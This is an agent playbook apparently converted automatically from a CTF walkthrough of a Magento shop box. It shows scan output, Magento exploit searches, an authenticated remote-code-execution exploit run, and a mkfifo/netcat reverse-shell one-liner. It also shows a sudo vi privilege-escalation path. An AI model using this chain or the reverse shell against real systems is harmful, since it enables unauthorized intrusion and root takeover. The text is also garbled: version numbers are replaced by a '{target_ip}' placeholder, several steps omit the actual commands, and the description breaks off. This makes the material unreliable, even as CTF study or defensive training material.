---
id: challenge-walkthrough-e8e0e6
name: Walkthrough (cfe138)
description: 1,Recon page check To be honest, in this place, nothing useful for us. So I would try to get the exploits and try them to hope they gonna worked. Then we can login successfully into http://{target_ip}/index.php/admin And we can also get the version Magento ver. {target_ip} from the bottom of this page. Magento CE < {target_ip} - (Authenticated) Remote Code | php/webapps/37811.py seems like a good choice for us. In this place, because of python2, the exploit script seems like not valid or good here. So i prefer another one https://github.com/Hackhoven/Magento-RCE.git In this place, I could not 
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [netcat, python, file, git]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-a0855dcdaf04
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-a0855dcdaf04.json` (`TECH-F166A2061915164F`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 b6:55:2b:d2:4e:8f:a3:81:72:61:37:9a:12:f6:24:ec (RSA) | 256 2e:30:00:7a:92:f0:89:30:59:c1:77:56:ad:51:c0:ba (ECDSA) |_ 256 4c:50:d5:f2:70:c5:fd:c4:b2:f0:bc:42:20:32:64:34 (ED25519) 80/tcp open http Apache httpd 2.4.29 ((Ubuntu)) |_http-title: Did not follow redirect to http://swagshop.htb/ |_http-server-header: Apache/2.4.29 (Ubuntu) Service Info: OS: Linux; CPE: cpe:/o:l

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
/media                (Status: 301) [Size: 312] [--> http://swagshop.htb/media/]
/includes             (Status: 301) [Size: 315] [--> http://swagshop.htb/includes/]
/lib                  (Status: 301) [Size: 310] [--> http://swagshop.htb/lib/]
/app                  (Status: 301) [Size: 310] [--> http://swagshop.htb/app/]
/js                   (Status: 301) [Size: 309] [--> http://swagshop.htb/js/]
/shell                (Status: 301) [Size: 312] [--> http://swagshop.htb/shell/]
/skin                 (Status: 301) [Size: 311] [--> http://swagshop.htb/skin/]
/var                  (Status: 301) [Size: 310] [--> http://swagshop.htb/var/]
/errors               (Status: 301) [Size: 313] [--> http://swagshop.htb/errors/]
/mage                 (Status: 200) [Size: 1319]
/server-status        (Status: 403) [Size: 277]
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** python2 poc.py {target_ip} WORKED Check http://{target_ip}/admin with creds ypwq:123

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: searchsploit Magento ---------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------- --------------------------------- eBay Magento {target_ip} - PHP FPM XML eXternal Entity | php/webapps/38573.txt eBay Magento CE {target_ip} - Unrestricted Cron Script | php/webapps/38651.txt Magento 1.2 - '/app/code/core/Mage/Admin/Model/Sess | php/webapps/32808.txt Magento 1.2 - '/app/code/core/Mage/Adminhtml/contro | php/webapps/32809.txt Magento 1.2 - 'downloader/index.php' Cross-Site Scr | php/webapps/32810.txt Magento < 2.0.6 - Arbitrary Unserialize / Arbitrary | php/webapps/39838.php Magento CE < {target_ip} - (Authenticated) Remote Code | php/webapps/37811.py Magento eCommerce - Local File Disclosure | php/webapps/19793.txt Magento eCommerce - Remote Code Execution | xml/webapps/37977.py Magento eCommerce CE v2.3.5-p2 - Blind 

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
python3 magento-rce-exploit.py http://swagshop.htb/index.php/admin/ whoami
Form name: None
Control name: form_key
Control name: login[username]
Control name: dummy
Control name: login[password]
Control name: None
www-data

So the rce payload would be
python3 magento-rce-exploit.py 'http://swagshop.htb/index.php/admin' "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 443 >/tmp/f"
```

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: sudo -l Matching Defaults entries for www-data on swagshop: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User www-data may run the following commands on swagshop: (root) NOPASSWD: /usr/bin/vi /var/www/html/*

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
